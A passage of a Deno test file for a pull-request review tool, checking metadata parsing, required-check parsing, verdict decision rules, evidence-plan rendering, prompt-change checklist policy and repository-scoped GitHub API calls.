    for (const operator of ["&&", "||", ";", "|&", "$(", "`", "\n"]) {
      assertEquals(projection.includes(operator), false, operator);
    }
  }
});

Deno.test("REST metadata parses the documented projection and validates targets case-insensitively", () => {
  const metadata = parseZooPrRestMetadata({
    number: 1425,
    url: "https://github.com/Zoo-Code-Org/Zoo-Code/pull/1425",
    baseRepo: "Zoo-Code-Org/Zoo-Code",
    baseSha: "a".repeat(40),
    headSha: "b".repeat(40),
    headRepo: "Zoo-Code-Org/Zoo-Code",
  });
  assertEquals(metadata !== null, true);
  assertEquals(metadata!.crossRepository, false);
  assertEquals(metadata!.number, 1425);
  // Same-repo vs fork derivation is case-insensitive.
  assertEquals(
    parseZooPrRestMetadata({
      number: 1,
      url: "u",
      baseRepo: "Org/Repo",
      baseSha: "a",
      headSha: "b",
      headRepo: "org/REPO",
    })!.crossRepository,
    false,
  );
  assertEquals(
    parseZooPrRestMetadata({
      number: 1,
      url: "u",
      baseRepo: "Org/Repo",
      baseSha: "a",
      headSha: "b",
      headRepo: "other/repo",
    })!.crossRepository,
    true,
  );
  assertEquals(parseZooPrRestMetadata(null), null);
  assertEquals(parseZooPrRestMetadata({ number: "x" }), null);
  assertEquals(parseZooPrRestMetadata([]), null);

  const target = { owner: "Zoo-Code-Org", repo: "Zoo-Code", number: "1425" };
  assertEquals(validateZooPrRestMetadataTarget(metadata!, target), "ok");
  assertEquals(
    validateZooPrRestMetadataTarget(metadata!, {
      ...target,
      owner: "zoo-code-org",
      repo: "zoo-code",
    }),
    "ok",
  );
  assertEquals(
    validateZooPrRestMetadataTarget(metadata!, { ...target, number: "1426" }),
    "target-mismatch",
  );
  assertEquals(
    validateZooPrRestMetadataTarget(metadata!, {
      owner: "other",
      repo: "repo",
      number: "1425",
    }),
    "target-mismatch",
  );
});

Deno.test("required-check TSV parsing accepts the documented shape and rejects violations", () => {
  assertEquals(ZOO_REQUIRED_CHECK_KNOWN_STATES.length, 5);
  const parsed = parseZooRequiredChecksOutput(
    "ci/build\tBuild\thttps://ci.example/1\tPASS\t1m\t\n ci/test\tTest\thttps://ci.example/2\tFAIL\t2m\t\n",
  );
  assertEquals(parsed !== null, true);
  assertEquals(parsed!.length, 2);
  assertEquals(parsed![0], { name: "ci/build", state: "PASS" });
  assertEquals(parsed![1], { name: "ci/test", state: "FAIL" });
  // Any line without a documented state rejects the whole output.
  assertEquals(
    parseZooRequiredChecksOutput("ci/x\tx\thttps://x\tWEIRD\t1m\t"),
    null,
  );
  assertEquals(parseZooRequiredChecksOutput("only-a-name"), null);
  assertEquals(parseZooRequiredChecksOutput(""), null);
  assertEquals(parseZooRequiredChecksOutput("\n\n"), null);
});

Deno.test("review provenance parses into nullable entries and rejects non-array shapes", () => {
  const entries = parseZooPrReviewProvenance([
    {
      author: "coderabbitai",
      authorType: "Bot",
      id: 7,
      url: "https://github.com/o/r/pull/1#pullrequestreview-7",
      submittedAt: "2026-01-01T00:00:00Z",
      associatedSha: "c".repeat(40),
    },
    { author: null },
  ]);
  assertEquals(entries !== null, true);
  assertEquals(entries!.length, 2);
  assertEquals(entries![0].authorType, "Bot");
  assertEquals(entries![0].id, 7);
  assertEquals(entries![1].author, null);
  assertEquals(entries![1].associatedSha, null);
  assertEquals(parseZooPrReviewProvenance({}), null);
  assertEquals(parseZooPrReviewProvenance([42]), null);
});

// ---------------------------------------------------------------------------
// 7. Verdict semantics
// ---------------------------------------------------------------------------

function baseDecision(
  overrides: Partial<ZooVerdictDecisionInput> = {},
): ZooVerdictDecisionInput {
  return {
    actionableFindings: 0,
    materialCoverageGaps: 0,
    validationRan: false,
    validationPassed: false,
    evidenceSupportsDecision: true,
    materialUncertainty: false,
    ...overrides,
  };
}

Deno.test("exactly five verdicts are defined", () => {
  assertEquals([...ZOO_REVIEW_VERDICTS], [
    "REVIEW-ONLY PASS",
    "VALIDATED PASS",
    "FAIL",
    "INCONCLUSIVE",
    "ESCALATE",
  ]);
});

Deno.test("a successful validation cannot override semantic findings", () => {
  assertEquals(
    decideZooReviewVerdict(
      baseDecision({
        actionableFindings: 1,
        validationRan: true,
        validationPassed: true,
      }),
    ),
    "FAIL",
  );
  assertEquals(
    decideZooReviewVerdict(
      baseDecision({ actionableFindings: 2, validationRan: true }),
    ),
    "FAIL",
  );
  // No path returns a PASS while findings or gaps remain.
  for (const findings of [1, 2, 7]) {
    const verdict = decideZooReviewVerdict(
      baseDecision({ actionableFindings: findings }),
    );
    assertEquals(verdict === "FAIL" || verdict === "ESCALATE", true);
  }
});

Deno.test("a pass requires zero actionable findings and no material coverage gaps", () => {
  assertEquals(
    decideZooReviewVerdict(baseDecision()),
    "REVIEW-ONLY PASS",
  );
  assertEquals(
    decideZooReviewVerdict(
      baseDecision({ validationRan: true, validationPassed: true }),
    ),
    "VALIDATED PASS",
  );
  assertEquals(
    decideZooReviewVerdict(baseDecision({ materialCoverageGaps: 1 })),
    "FAIL",
  );
  assertEquals(
    decideZooReviewVerdict(
      baseDecision({
        materialCoverageGaps: 1,
        validationRan: true,
        validationPassed: true,
      }),
    ),
    "FAIL",
    "coverage gaps block any PASS, even with green validation",
  );
});

Deno.test("offline remote evidence is unavailable, not failed, and only blocks the verdict when it leaves the decision unsupported", () => {
  // Offline remote evidence alone does not invalidate a supported local decision.
  assertEquals(
    decideZooReviewVerdict(baseDecision()),
    "REVIEW-ONLY PASS",
  );
  // Evidence insufficiency (e.g., unverifiable fingerprint) is INCONCLUSIVE
  // even when a validation happened to pass.
  assertEquals(
    decideZooReviewVerdict(
      baseDecision({
        evidenceSupportsDecision: false,
        validationRan: true,
        validationPassed: true,
      }),
    ),
    "INCONCLUSIVE",
  );
});

Deno.test("non-blocking findings map to FAIL when actionable and ESCALATE/INCONCLUSIVE when judgment or evidence is insufficient", () => {
  // Actionable, judgment sufficient → FAIL.
  assertEquals(
    decideZooReviewVerdict(baseDecision({ actionableFindings: 1 })),
    "FAIL",
  );
  // Judgment insufficient → ESCALATE takes precedence over FAIL.
  assertEquals(
    decideZooReviewVerdict(
      baseDecision({ actionableFindings: 1, materialUncertainty: true }),
    ),
    "ESCALATE",
  );
  // Evidence insufficient → INCONCLUSIVE takes precedence over everything.
  assertEquals(
    decideZooReviewVerdict(
      baseDecision({ actionableFindings: 1, evidenceSupportsDecision: false }),
    ),
    "INCONCLUSIVE",
  );
});

// ---------------------------------------------------------------------------
// 8. Rendering: plan objects render into enumerated instructions
// ---------------------------------------------------------------------------

Deno.test("rendered plans are enumerated, name each command, and state the budget", () => {
  const rendered = renderZooEvidencePlan(ZOO_BRANCH_EVIDENCE_PLAN);
  const lines = rendered.split("\n");
  assertEquals(lines.length, ZOO_BRANCH_EVIDENCE_PLAN.items.length);
  lines.forEach((line, index) => {
    assertStringIncludes(line, `${index + 1}.`);
  });
  for (const item of ZOO_BRANCH_EVIDENCE_PLAN.items) {
    assertStringIncludes(rendered, `\`<id=${item.id}>\``);
    assertStringIncludes(rendered, item.program);
    assertStringIncludes(rendered, `Budget: ${item.unitCost} unit(s)`);
  }
  const budget = renderZooEvidenceBudget(ZOO_BRANCH_EVIDENCE_PLAN);
  assertStringIncludes(
    budget,
    `Planned evidence units: ${zooEvidencePlanUnits(ZOO_BRANCH_EVIDENCE_PLAN)}`,
  );
  assertStringIncludes(
    budget,
    `at most ${MAX_ZOO_REVIEW_EVIDENCE_UNITS}`,
  );
  // The rendered budget states the partition, so instructions cannot drift
  // from the enforced reservations.
  assertStringIncludes(
    budget,
    "reserved: 10 snapshot (the one conditional protective-history query shares this reservation and runs only while a snapshot unit remains), 2 CI synthesis, 1 runtime introspection, 1 targeted validation",
  );
  assertStringIncludes(
    renderZooEvidenceBudget(ZOO_CI_SYNTHESIS_PLAN),
    "executed ceiling 2",
  );
});

// ---------------------------------------------------------------------------
// 9. Triggered prompt-change checklist and evidence rules (construction
//    checks of policy data and decisions; not model-behavior evidence)
// ---------------------------------------------------------------------------

function promptChangeInput(
  overrides: Partial<
    Parameters<typeof dispositionZooPromptChange>[0]
  > = {},
): Parameters<typeof dispositionZooPromptChange>[0] {
  return {
    category: "executable-instruction",
    meaningUnchanged: false,
    safeguardsUnchanged: false,
    claimsMeasuredImprovement: false,
    relevantComparativeEvidenceAvailable: false,
    materialSafetyRisk: false,
    ...overrides,
  };
}

Deno.test("the triggered prompt-change checklist has five fields, seven stages, and four evidence levels", () => {
  assertEquals([...ZOO_PROMPT_CHANGE_CHECKLIST_FIELDS], [
    "Claim",
    "Path",
    "Evidence",
    "Gate",
    "Cost",
  ]);
  assertEquals([...ZOO_PROMPT_CHANGE_TRACE_STAGES], [
    "construction/delivery",
    "model output",
    "validation",
    "normalization",
    "fallback",
    "final result",
    "mistake/accounting",
  ]);
  assertEquals([...ZOO_PROMPT_CHANGE_EVIDENCE_LEVELS], [
    "construction test",
    "deterministic runtime contract",
    "recorded model behavior",
    "comparative model evaluation",
  ]);
  assertStringIncludes(
    ZOO_PROMPT_CHANGE_TRIGGER,
    "changes executable model instructions",
  );
  assertStringIncludes(
    ZOO_PROMPT_CHANGE_TRIGGER,
    "reliability, safety, tool use, cost, or latency",
  );
  assertStringIncludes(
    ZOO_PROMPT_CHANGE_EVIDENCE_RULES.exemption,
    "semantic-equivalence check plus the construction checks",
  );
  assertStringIncludes(
    ZOO_PROMPT_CHANGE_EVIDENCE_RULES.constructionLimits,
    "Construction tests do not prove compliance",
  );
  assertStringIncludes(
    ZOO_PROMPT_CHANGE_EVIDENCE_RULES.constructionLimits,
    "runtime fixtures do not prove prevention rates",
  );
});

Deno.test("meaning-preserving corrections reduce to semantic equivalence plus construction checks", () => {
  const disposition = dispositionZooPromptChange(
    promptChangeInput({
      category: "meaning-preserving-correction",
      meaningUnchanged: true,
      safeguardsUnchanged: true,
    }),
  );
  assertEquals(disposition.checklistRequired, false);
  assertEquals(disposition.semanticEquivalenceOnly, true);
  assertEquals(disposition.absentModelEvalBlocksApproval, false);
  assertEquals(disposition.requiresComparativeEvidenceOrNarrowerClaim, false);
  assertEquals(disposition.totalTaskCostMetricsRequired, false);
});

Deno.test("a correction that changes meaning loses the exemption", () => {
  const disposition = dispositionZooPromptChange(
    promptChangeInput({ category: "meaning-preserving-correction" }),
  );
  assertEquals(disposition.checklistRequired, true);
  assertEquals(disposition.semanticEquivalenceOnly, false);
  assertStringIncludes(
    disposition.reasons.join(" "),
    "exemption no longer applies",
  );
});

Deno.test("low-risk wording with unchanged safeguards never blocks on an absent model evaluation", () => {
  const disposition = dispositionZooPromptChange(
    promptChangeInput({
      category: "wording-unchanged-safeguards",
      safeguardsUnchanged: true,
    }),
  );
  assertEquals(disposition.checklistRequired, true);
  assertEquals(disposition.absentModelEvalBlocksApproval, false);
  assertStringIncludes(
    disposition.reasons.join(" "),
    "not blocked by an absent model evaluation",
  );
  assertStringIncludes(disposition.reasons.join(" "), "not zero");
});

Deno.test("measured-improvement claims need comparative evidence or a narrower claim", () => {
  const unevidenced = dispositionZooPromptChange(
    promptChangeInput({
      category: "cost-or-latency-claim",
      claimsMeasuredImprovement: true,
    }),
  );
  assertEquals(unevidenced.requiresComparativeEvidenceOrNarrowerClaim, true);
  assertEquals(unevidenced.totalTaskCostMetricsRequired, true);
  assertEquals(unevidenced.absentModelEvalBlocksApproval, false);
  assertStringIncludes(
    unevidenced.reasons.join(" "),
    "narrow the claim or supply a version-matched comparison",
  );
  const evidenced = dispositionZooPromptChange(
    promptChangeInput({
      category: "cost-or-latency-claim",
      claimsMeasuredImprovement: true,
      relevantComparativeEvidenceAvailable: true,
    }),
  );
  assertEquals(evidenced.requiresComparativeEvidenceOrNarrowerClaim, false);
  assertEquals(evidenced.totalTaskCostMetricsRequired, true);
});

Deno.test("material safety risk blocks on missing evidence and is never resolved by narrowing", () => {
  const unevidenced = dispositionZooPromptChange(
    promptChangeInput({
      category: "reliability-or-safety-claim",
      claimsMeasuredImprovement: true,
      materialSafetyRisk: true,
    }),
  );
  assertEquals(unevidenced.checklistRequired, true);
  assertEquals(unevidenced.absentModelEvalBlocksApproval, true);
  assertStringIncludes(
    unevidenced.reasons.join(" "),
    "narrowing does not resolve material safety risk",
  );
  const evidenced = dispositionZooPromptChange(
    promptChangeInput({
      category: "reliability-or-safety-claim",
      claimsMeasuredImprovement: true,
      materialSafetyRisk: true,
      relevantComparativeEvidenceAvailable: true,
    }),
  );
  assertEquals(evidenced.absentModelEvalBlocksApproval, false);
});

Deno.test("cost and latency claims always require total task metrics", () => {
  const disposition = dispositionZooPromptChange(
    promptChangeInput({ category: "cost-or-latency-claim" }),
  );
  assertEquals(disposition.totalTaskCostMetricsRequired, true);
  assertStringIncludes(
    disposition.reasons.join(" "),
    "total task metrics",
  );
  assertEquals(
    dispositionZooPromptChange(
      promptChangeInput({ category: "tool-use-claim" }),
    ).totalTaskCostMetricsRequired,
    false,
  );
});

Deno.test("the shared render states the checklist, stages, and every evidence rule", () => {
  const rendered =
    `${renderZooPromptChangeChecklistFields()} ${renderZooPromptChangeEvidenceRules()}`;
  for (const field of ZOO_PROMPT_CHANGE_CHECKLIST_FIELDS) {
    assertStringIncludes(rendered, field);
  }
  for (const stage of ZOO_PROMPT_CHANGE_TRACE_STAGES) {
    assertStringIncludes(rendered, stage);
  }
  for (const level of ZOO_PROMPT_CHANGE_EVIDENCE_LEVELS) {
    assertStringIncludes(rendered, level);
  }
  assertStringIncludes(rendered, "Never invent measurements");
  assertStringIncludes(rendered, "total task metrics");
});

Deno.test("a deterministic targeted-validation failure is FAIL, not a pass", () => {
  assertEquals(
    decideZooReviewVerdict(
      baseDecision({ validationRan: true, validationPassed: false }),
    ),
    "FAIL",
  );
  // The deterministic failure precedes escalation: a failed validation is
  // FAIL even when escalation criteria are also met.
  assertEquals(
    decideZooReviewVerdict(
      baseDecision({
        validationRan: true,
        validationPassed: false,
        materialUncertainty: true,
      }),
    ),
    "FAIL",
  );
  // Without a run, the same input keeps the review-only verdict.
  assertEquals(
    decideZooReviewVerdict(baseDecision({ validationPassed: false })),
    "REVIEW-ONLY PASS",
  );
});

Deno.test("an explicit current required-check failure at the captured exact SHA fails, and only that", () => {
  assertEquals(
    decideZooReviewVerdict(
      baseDecision({ requiredCheckFailedAtSnapshotSha: true }),
    ),
    "FAIL",
  );
  // Evidence insufficiency still wins: an unreadable snapshot stays
  // INCONCLUSIVE even with the failure signal.
  assertEquals(
    decideZooReviewVerdict(
      baseDecision({
        requiredCheckFailedAtSnapshotSha: true,
        evidenceSupportsDecision: false,
      }),
    ),
    "INCONCLUSIVE",
  );
  // The flag absent never fails the review by itself.
  assertEquals(
    decideZooReviewVerdict(baseDecision()),
    "REVIEW-ONLY PASS",
  );
});

Deno.test("each PR REST evidence call is scoped to the target repository", () => {
  for (
    const plan of [
      ZOO_PR_EXACT_MATCH_EVIDENCE_PLAN,
      ZOO_PR_REMOTE_ONLY_EVIDENCE_PLAN,
    ]
  ) {
    for (const item of plan.items.filter(({ program }) => program === "gh")) {
      if (item.args[0] === "repo" && item.args[1] === "view") continue;
      assertEquals(item.args.slice(0, 3), ["api", "--hostname", "github.com"]);
      assertStringIncludes(item.args[3], "repos/<owner>/<repo>/");
    }
  }
});
